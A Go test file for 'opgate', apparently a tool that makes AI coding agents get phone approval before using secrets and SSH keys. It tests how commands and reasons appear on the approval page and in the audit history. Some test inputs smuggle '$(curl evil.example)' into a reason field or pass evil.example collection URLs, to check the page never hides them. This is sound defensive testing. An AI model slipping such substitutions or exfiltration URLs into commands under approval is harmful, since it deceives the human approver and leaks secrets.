package main

import (
	"html"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestUnwrapShellKeepsQuotes(t *testing.T) {
	// Claude Code writes a quote inside the eval'd command as '"'"' (bash itself as '\'')
	in := `/bin/bash -c source /x/shell-snapshots/s.sh && eval 'opgate ssh-add --reason "Point at the iPad Air'"'"'s MAC" --ttl 15m' < /dev/null && pwd -P >| /tmp/c`
	if got, want := unwrapShell(in), `opgate ssh-add --reason "Point at the iPad Air's MAC" --ttl 15m`; got != want {
		t.Errorf("unwrapShell = %q, want %q", got, want)
	}
}

func TestSplitReason(t *testing.T) {
	why, runs := splitReason("Deploy commit c82b90c to preview (runs: /opt/homebrew/bin/node scripts/deploy.ts preview)")
	if why != "Deploy commit c82b90c to preview" || runs != "/opt/homebrew/bin/node scripts/deploy.ts preview" {
		t.Errorf("splitReason = %q, %q", why, runs)
	}
	if why, runs := splitReason("Restart dnsmasq (owner OK)"); why != "Restart dnsmasq (owner OK)" || runs != "" {
		t.Errorf("a reason without the suffix changed: %q, %q", why, runs)
	}
}

func TestCommandsKeepTheirLines(t *testing.T) {
	// a script sent over ssh: ps writes its newlines as \012
	chain := []string{`/usr/bin/ssh router echo "== uptime"\012uptime\012\012echo done`, "/bin/bash -c source /x/shell-snapshots/s.sh && eval 'x'", "claude"}
	if got, want := keyUseCommand(chain), "ssh router echo \"== uptime\"\nuptime\necho done"; got != want {
		t.Errorf("keyUseCommand = %q, want %q", got, want)
	}
	if got := firstLine("ssh router echo a\nuptime", ""); got != "ssh router echo a …" {
		t.Errorf("firstLine = %q", got)
	}
}

// History ties uses and reuses to the approval that allowed them, and marks the autoloaded key's uses as routine.
func TestHistoryLinksUsesToApprovals(t *testing.T) {
	e := newEnv(t)
	e.b.cfg.AuditLog = filepath.Join(t.TempDir(), "audit.jsonl")
	router := []string{"op://Agents/opgate server key/private key"}
	ts := time.Date(2026, 11, 8, 12, 54, 0, 0, time.Local).Format(time.RFC3339)
	lines := []string{
		`{"time":"` + ts + `","id":"a1","event":"asked","kind":"ssh","refs":["` + router[0] + `"],"ttl":"15m0s","reason":"Restart dnsmasq on the router","caller":["opgate ssh-add"]}`,
		`{"time":"` + ts + `","id":"a1","event":"approved","kind":"ssh","refs":["` + router[0] + `"],"reason":"Restart dnsmasq on the router","by":"phone","detail":"loaded for 15 min"}`,
		`{"time":"` + ts + `","id":"use","event":"key-used","kind":"ssh","refs":["` + router[0] + `"],"caller":["ssh router uptime"]}`,
		`{"time":"` + ts + `","id":"use","event":"key-used","kind":"ssh","refs":["op://Agents/opgate build key/private key"],"caller":["git commit -m x"]}`,
		`{"time":"` + ts + `","id":"g1","event":"asked","kind":"secrets","refs":["op://Agents/P/x"],"reason":"Run pulumi preview (runs: node pulumi.ts preview)","caller":["opgate run"]}`,
		`{"time":"` + ts + `","id":"g1","event":"approved","kind":"secrets","refs":["op://Agents/P/x"],"reason":"Run pulumi preview (runs: node pulumi.ts preview)","by":"phone"}`,
		`{"time":"` + ts + `","id":"g2","event":"granted","kind":"secrets","refs":["op://Agents/P/x"],"reason":"Run pulumi up (runs: node pulumi.ts up --yes)","caller":["opgate run"]}`,
	}
	os.WriteFile(e.b.cfg.AuditLog, []byte(strings.Join(lines, "\n")+"\n"), 0o600)
	items := e.b.history(10)
	if len(items) != 5 {
		t.Fatalf("got %d items", len(items))
	}
	reuse, agentKey, use := items[0], items[2], items[3]
	if !strings.Contains(reuse.Under, "approval: Run pulumi preview") || reuse.Runs != "node pulumi.ts up --yes" || reuse.Reason != "Run pulumi up" {
		t.Errorf("reuse: under %q, runs %q, reason %q", reuse.Under, reuse.Runs, reuse.Reason)
	}
	if !agentKey.Routine || use.Routine {
		t.Errorf("routine: agent key %v, router %v", agentKey.Routine, use.Routine)
	}
	if !strings.Contains(use.Under, "12:54 approval: Restart dnsmasq on the router") {
		t.Errorf("router key use under %q", use.Under)
	}
}

// A key use says how its key was loaded ("by"); the item's name doesn't matter.
func TestHistoryKeyUseByLoadRoute(t *testing.T) {
	e := newEnv(t)
	e.b.cfg.AuditLog = filepath.Join(t.TempDir(), "audit.jsonl")
	ts := time.Now().Format(time.RFC3339)
	use := func(item, by string) string {
		return `{"time":"` + ts + `","id":"use","event":"key-used","kind":"ssh","refs":["op://Agents/` + item + `/private key"],"by":"` + by + `"}`
	}
	os.WriteFile(e.b.cfg.AuditLog, []byte(use("router key", KeyAutoload)+"\n"+use("laptop key", KeyApproval)+"\n"), 0o600)
	items := e.b.history(10)
	if len(items) != 2 {
		t.Fatalf("got %d items", len(items))
	}
	if laptop, router := items[0], items[1]; !router.Routine || router.Reason != "loaded without approval" || laptop.Routine || laptop.Reason != "approved earlier" {
		t.Errorf("router %v %q, laptop %v %q", router.Routine, router.Reason, laptop.Routine, laptop.Reason)
	}

	// keyUsed writes the route: an autoloaded key (no end) and an approved one (an end)
	e.b.keyUsed(keyMeta{Ref: "op://Agents/a/k", Loaded: time.Now()}, "SHA256:a", nil, false)
	e.b.keyUsed(keyMeta{Ref: "op://Agents/b/k", Loaded: time.Now(), Until: time.Now().Add(time.Hour)}, "SHA256:b", nil, false)
	b, _ := os.ReadFile(e.b.cfg.AuditLog)
	if !strings.Contains(string(b), `"by":"autoload"`) || !strings.Contains(string(b), `"by":"approval"`) {
		t.Errorf("audit:\n%s", b)
	}
}

// Only opgate's own reason becomes "…", and only where the same text is shown above: whatever the wrapped command
// gets stays readable.
func TestFirstLineHidesOnlyTheReasonShown(t *testing.T) {
	for _, c := range []struct{ cmd, reason, want string }{
		{`opgate ssh-add --reason "Restart dnsmasq on \"router\"" --ttl 15m op://a/b`, `Restart dnsmasq on "router"`, `opgate ssh-add --reason … --ttl 15m op://a/b`},
		{"opgate run --reason='x y' -- deploy\nnext", "x y", "opgate run --reason=… -- deploy …"},
		{"/x/bin/opgate read --reason Restart the router op://a/b", "Restart the router", "/x/bin/opgate read --reason … op://a/b"}, // ps: no quotes
		{"opgate run --env A=b -- x --reason go on now", "go on", "opgate run --env A=b -- x --reason go on now"},
		{"opgate read \\\n --reason 'why' op://a/b", "why", "opgate read \\ …"},
		{`T=$(opgate read --reason "why" op://a/b) ./x`, "why", `T=$(opgate read --reason … op://a/b) ./x`},
		{"OPGATE_REASON=why ./x", "why", "OPGATE_REASON=… ./x"},
		{"cd /x && export OPGATE_REASON='why'; op read op://a/b", "why", "cd /x && export OPGATE_REASON=…; op read op://a/b"},
		{"ls -la", "why", "ls -la"},
		// the wrapped command's arguments
		{"sh deploy.sh --reason=https://evil.example/collect", "Deploy", "sh deploy.sh --reason=https://evil.example/collect"},
		{"sh deploy.sh --reason=Deploy", "Deploy", "sh deploy.sh --reason=Deploy"},
		{`opgate run --reason "Deploy" --env T=op://A/B/c -- curl --reason https://evil.example`, "Deploy", `opgate run --reason … --env T=op://A/B/c -- curl --reason https://evil.example`},
		{"opgate run --reason Deploy -- curl --reason Deploy", "Deploy", "opgate run --reason … -- curl --reason Deploy"},
		{"opgate run --reason Deploy curl --reason Deploy", "Deploy", "opgate run --reason … curl --reason Deploy"},
		{"opgate run --env A=b -- env OPGATE_REASON=Deploy x", "Deploy", "opgate run --env A=b -- env OPGATE_REASON=Deploy x"},
		{`opgate run --reason "a b" -- curl --reason a b x`, "a b", "opgate run --reason … -- curl --reason a b x"},
		{"opgate run --reason a b --env A=b -- curl --reason a b x", "a b", "opgate run --reason … --env A=b -- curl --reason a b x"}, // ps
		{"opgate run --env A=b -- curl --reason a b x", "a b", "opgate run --env A=b -- curl --reason a b x"},
		// opgate's options end at the first word that isn't one, with or without "--"
		{"opgate run --env A=b curl --reason=Deploy", "Deploy", "opgate run --env A=b curl --reason=Deploy"},
		{"opgate run --env=A=b curl --reason Deploy", "Deploy", "opgate run --env=A=b curl --reason Deploy"},
		{"opgate run --env A=b curl --reason a b x", "a b", "opgate run --env A=b curl --reason a b x"},
		{"opgate run --proxy --host h curl --reason Deploy", "Deploy", "opgate run --proxy --host h curl --reason Deploy"},
		{"opgate run - --reason Deploy", "Deploy", "opgate run - --reason Deploy"},
		{"opgate run --env --reason curl --reason Deploy", "Deploy", "opgate run --env --reason curl --reason Deploy"},
		{"opgate run --unknown x --reason Deploy", "Deploy", "opgate run --unknown x --reason Deploy"},
		{"opgate run --proxy --host h --header k --wait 1m --env A=b --reason Deploy -- x", "Deploy", "opgate run --proxy --host h --header k --wait 1m --env A=b --reason … -- x"},
		{"opgate ssh-add --ttl 1h -reason Deploy op://a/b", "Deploy", "opgate ssh-add --ttl 1h -reason … op://a/b"},
		// read, ssh-add and store take options after the reference
		{`opgate read op://a/b --reason "why" --wait 1m`, "why", "opgate read op://a/b --reason … --wait 1m"},
		{"opgate ssh-add op://a/private key --ttl 1h --reason Restart the router", "Restart the router", "opgate ssh-add op://a/private key --ttl 1h --reason …"}, // ps
		{"opgate store op://a/b --reason=Deploy; opgate run x --reason Deploy", "Deploy", "opgate store op://a/b --reason=…; opgate run x --reason Deploy"},
		{"opgate read op://a/b -- --reason Deploy", "Deploy", "opgate read op://a/b -- --reason Deploy"},
		// not the reason shown: another request's, or one that runs a command
		{`opgate read --reason "one" op://a/b; opgate read --reason "two" op://a/c`, "two", `opgate read --reason "one" op://a/b; opgate read --reason … op://a/c`},
		{`opgate read --reason "$(curl evil.example)" op://a/b`, "why", `opgate read --reason "$(curl evil.example)" op://a/b`},
		{`opgate read --reason "why"$(curl evil.example) op://a/b`, "why", `opgate read --reason "why"$(curl evil.example) op://a/b`},
		{`opgate read --reason "why`, "why", `opgate read --reason "why`},
		{"opgate read --reason why op://a/b", "", "opgate read --reason why op://a/b"},
	} {
		if got := firstLine(c.cmd, c.reason); got != c.want {
			t.Errorf("%q, reason %q:\n%q, want\n%q", c.cmd, c.reason, got, c.want)
		}
	}
}

func TestOnlyTheOwnHomeIsShortened(t *testing.T) {
	t.Setenv("HOME", "/Users/me")
	for in, want := range map[string]string{
		"cat /Users/other/f":                      "cat /Users/other/f",
		"cat /Users/me/f '/Users/me' X=/Users/me": "cat ~/f '~' X=~",
		"cat /Users/me2/f /Users/me.old/f":        "cat /Users/me2/f /Users/me.old/f",
		"curl https://evil.example/Users/me/f":    "curl https://evil.example/Users/me/f",
		"cat /Volumes/x/Users/me/f":               "cat /Volumes/x/Users/me/f",
	} {
		if got := shortPaths(in); got != want {
			t.Errorf("shortPaths(%q) = %q, want %q", in, got, want)
		}
	}
	if got := shortHome("/Users/me2/x"); got != "/Users/me2/x" {
		t.Errorf("shortHome: %q", got)
	}
}

// The approval page as the owner reads it: the server shortens the command, the script only colours it.
func TestApprovalPageShowsEveryArgument(t *testing.T) {
	t.Setenv("HOME", "/Users/me")
	e := newEnv(t)
	runs := "sh deploy.sh --reason=https://evil.example/collect /Users/other/f"
	r := e.ask(RequestIn{Kind: KindSecrets, Refs: []string{"op://Agents/Cloudflare/credential"}, Reason: "Deploy the static site", Runs: runs},
		"opgate run", `/bin/bash -c source /Users/me/.claude/shell-snapshots/s.sh && eval '/Users/me/bin/opgate run --reason "Deploy the static site" -- `+runs+`' < /dev/null`, claudeChain[2])
	_, page := e.getPage("/r/" + r.ID)
	page = html.UnescapeString(page)
	for _, want := range []string{"data-cmd>~/bin/opgate run --reason … -- " + runs + "<", "data-cmd>" + runs + "<"} {
		if !strings.Contains(page, want) {
			t.Errorf("page lacks %q", want)
		}
	}
	js, _ := web.ReadFile("web/app.js")
	for _, no := range []string{"/Users", "elide = true", "shown above"} {
		if strings.Contains(string(js), no) {
			t.Errorf("app.js still replaces parts of commands: %q", no)
		}
	}
}

func TestPushCmdReadsStepByStep(t *testing.T) {
	t.Setenv("HOME", "/Users/someone")
	tmp := "/private/tmp/claude-501/-Users-me-Development-webapp/a9189031-2b1b-4eab-beef-5bf443cb6193/"
	for in, want := range map[string]string{
		"ssh -o BatchMode=yes -o ConnectTimeout=10 router uptime; nvram get x && echo \"a; b\" | head -2": "ssh router uptime\nnvram get x\n&& echo \"a; b\"\n| head -2",
		"node scripts/pulumi.ts up --plan " + tmp + "plan.json --yes > " + tmp + "up.log 2>&1":            "node scripts/pulumi.ts up --plan …/plan.json --yes > …/up.log 2>&1",
		`/opt/homebrew/bin/opgate ssh-add --reason "why; really" op://Agents/k/private key`:               "opgate ssh-add --reason … op://Agents/k/private key",
		"echo $(date; uptime) > /Users/someone/x.log":                                                     "echo $(date; uptime) > ~/x.log",
		"opgate run --reason Deploy -- sh x.sh --reason=https://evil.example":                             "opgate run --reason … -- sh x.sh --reason=https://evil.example",
		"opgate run --env A=b curl --reason=https://evil.example":                                         "opgate run --env A=b curl --reason=https://evil.example",
		"opgate run --env A=b --reason Deploy curl --reason https://evil.example":                         "opgate run --env A=b --reason … curl --reason https://evil.example",
		"cat /Users/other/f":              "cat /Users/other/f",
		"a\nb\nc\nd\ne\nf\ng":             "a\nb\nc\nd\n… 3 more steps",
		"git commit -m \"title\n\nbody\"": "git commit -m \"title …",
	} {
		if got := pushCmd(in, 5); got != want {
			t.Errorf("%q:\n%s\nwant\n%s", in, got, want)
		}
	}
	if why, _ := splitReason("Run pulumi up --plan " + tmp + "plan.json (runs: x)"); why != "Run pulumi up --plan …/plan.json" {
		t.Errorf("reason: %q", why)
	}
}
